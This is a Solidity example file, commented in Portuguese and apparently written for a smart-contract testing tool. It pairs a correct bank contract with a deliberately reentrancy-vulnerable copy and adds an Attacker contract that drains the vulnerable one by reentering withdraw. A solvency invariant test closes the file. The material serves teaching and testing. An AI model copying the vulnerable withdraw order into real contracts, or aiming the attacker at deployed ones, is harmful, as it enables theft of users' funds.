// SPDX-License-Identifier: MIT
pragma solidity ^0.8.27;

/// Banco simples, escrito no subconjunto MiniSol, em duas versões: uma correta e uma vulnerável
/// a reentrância, mais um contrato atacante.
/// Invariante esperado: address(this).balance >= soma dos saldos registrados.

interface IBank {
    function deposit() external payable;
    function withdraw() external;
}

/// Versão correta: zera o saldo antes da chamada externa (checks-effects-interactions).
contract Bank {
    mapping(address => uint256) public balances;

    event Deposit(address indexed account, uint256 amount);
    event Withdrawal(address indexed account, uint256 amount);

    error NothingToWithdraw();
    error TransferFailed();

    function deposit() public payable {
        balances[msg.sender] += msg.value;
        emit Deposit(msg.sender, msg.value);
    }

    function withdraw() public {
        uint256 amount = balances[msg.sender];
        if (amount == 0) revert NothingToWithdraw();
        balances[msg.sender] = 0;
        (bool ok, ) = msg.sender.call{value: amount}("");
        if (!ok) revert TransferFailed();
        emit Withdrawal(msg.sender, amount);
    }
}

/// Versão vulnerável: zera o saldo depois da chamada externa. Um atacante reentra em
/// withdraw a partir de receive e saca o mesmo saldo várias vezes.
contract VulnerableBank {
    mapping(address => uint256) public balances;

    event Deposit(address indexed account, uint256 amount);
    event Withdrawal(address indexed account, uint256 amount);

    error NothingToWithdraw();
    error TransferFailed();

    function deposit() public payable {
        balances[msg.sender] += msg.value;
        emit Deposit(msg.sender, msg.value);
    }

    function withdraw() public {
        uint256 amount = balances[msg.sender];
        if (amount == 0) revert NothingToWithdraw();
        (bool ok, ) = msg.sender.call{value: amount}("");
        if (!ok) revert TransferFailed();
        balances[msg.sender] = 0;
        emit Withdrawal(msg.sender, amount);
    }
}

/// Atacante: deposita e saca; a cada pagamento recebido, reentra em withdraw enquanto o banco
/// tiver saldo suficiente (até um limite de reentradas).
contract Attacker {
    IBank public immutable bank;
    uint256 public reentries;
    uint256 public constant MAX_REENTRIES = 10;

    constructor(IBank target) {
        bank = target;
    }

    function attack() public payable {
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }

    receive() external payable {
        if (address(bank).balance >= msg.value && reentries < MAX_REENTRIES) {
            reentries += 1;
            bank.withdraw();
        }
    }
}

/// Contrato de teste (F11b): `boitata test examples/Bank.sol` confere o invariante da versão
/// correta, com o atacante gerado pelo motor. As variantes com defeito estão em
/// case-studies/Bank.sol e tests/pbt/BankSolvency.sol.
contract BankTest {
    address constant A1 = address(uint160(0x10000));
    address constant A2 = address(uint160(0x20000));
    address constant A3 = address(uint160(0x30000));

    Bank public immutable bank;

    constructor(Bank b) {
        bank = b;
    }

    /// O banco guarda pelo menos o que deve aos atores.
    function invariant_solvent() public view returns (bool) {
        return address(bank).balance >= bank.balances(A1) + bank.balances(A2) + bank.balances(A3);
    }
}
